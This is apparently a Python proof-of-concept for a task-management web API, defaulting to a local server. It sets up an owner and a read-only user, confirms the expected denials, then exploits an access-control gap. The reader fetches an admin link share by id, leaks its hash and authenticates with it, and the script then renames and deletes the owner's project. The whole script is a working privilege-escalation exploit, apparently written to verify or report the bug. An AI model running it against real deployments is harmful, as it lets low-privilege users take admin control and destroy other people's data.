import json, sys, secrets, urllib.request, urllib.error

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3456").rstrip("/") + "/api/v1"

def req(method, path, body=None, token=None):
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(BASE + path, data=data, method=method)
    r.add_header("Content-Type", "application/json")
    if token:
        r.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(r, timeout=30) as resp:
            raw = resp.read()
            return resp.status, (json.loads(raw) if raw else None)
    except urllib.error.HTTPError as e:
        raw = e.read()
        try:
            return e.code, json.loads(raw)
        except Exception:
            return e.code, raw.decode(errors="replace")

def fail(msg):
    print("FAIL:", msg)
    sys.exit(1)

def user(prefix):
    name = prefix + secrets.token_hex(4)
    pw = "Passw0rd!" + secrets.token_hex(4)
    st, b = req("POST", "/register", {"username": name, "email": name + "@example.com", "password": pw})
    if st not in (200, 201):
        fail(f"register {name}: {st} {b}")
    st, b = req("POST", "/login", {"username": name, "password": pw})
    if st != 200:
        fail(f"login {name}: {st} {b}")
    return name, b["token"]

owner, otok = user("owner")
reader, rtok = user("reader")
print(f"[*] owner={owner} reader={reader}")

st, proj = req("PUT", "/projects", {"title": "secret project"}, otok)
if st not in (200, 201):
    fail(f"create project {st} {proj}")
pid = proj["id"]

st, b = req("PUT", f"/projects/{pid}/users", {"username": reader, "permission": 0}, otok)
if st not in (200, 201):
    fail(f"share project with reader {st} {b}")

st, share = req("PUT", f"/projects/{pid}/shares", {"name": "admin link", "permission": 2}, otok)
if st not in (200, 201):
    fail(f"create admin link share {st} {share}")
sid, real_hash = share["id"], share["hash"]
print(f"[*] project {pid}; owner created admin link share id={sid}; reader has read-only access")

# Control 1: reader can read the project (read-only)
st, _ = req("GET", f"/projects/{pid}", token=rtok)
if st != 200:
    fail(f"reader cannot read project ({st})")
# Control 2: reader may not modify the project
st, b = req("POST", f"/projects/{pid}", {"title": "hacked by reader"}, rtok)
print(f"[control] reader POST /projects/{pid} (update) -> {st}")
if st != 403:
    fail("control: read-only user could update project")
# Control 3: reader may not list link shares (admin-only, the post-fix check)
st, b = req("GET", f"/projects/{pid}/shares", token=rtok)
print(f"[control] reader GET /projects/{pid}/shares -> {st}")
if st != 403:
    fail(f"control: read-only user could list link shares: {st} {b}")

# Gap: read single share by id
st, b = req("GET", f"/projects/{pid}/shares/{sid}", token=rtok)
print(f"[gap] reader GET /projects/{pid}/shares/{sid} -> {st} {b if st != 200 else {k: b.get(k) for k in ('id','hash','permission')}}")
if st != 200 or not isinstance(b, dict) or b.get("hash") != real_hash:
    fail("single-share read did not leak the hash")
leaked = b["hash"]

st, b = req("POST", f"/shares/{leaked}/auth", {})
if st != 200:
    fail(f"auth with leaked hash: {st} {b}")
ltok = b["token"]
print("[gap] authenticated with leaked admin link share hash")

st, b = req("POST", f"/projects/{pid}", {"title": "renamed via leaked admin share"}, ltok)
print(f"[gap] update project with link-share token -> {st}")
if st != 200:
    fail(f"admin action with leaked share failed: {st} {b}")
st, b = req("GET", f"/projects/{pid}", token=otok)
if b.get("title") != "renamed via leaked admin share":
    fail("project title not changed")
st, b = req("DELETE", f"/projects/{pid}", token=ltok)
print(f"[gap] delete project with link-share token -> {st}")
if st != 200:
    fail(f"delete failed {st} {b}")
st, b = req("GET", f"/projects/{pid}", token=otok)
print(f"[gap] owner GET project after delete -> {st}")
if st != 404:
    fail("project still exists")
print("PROOF: OK")
sys.exit(0)
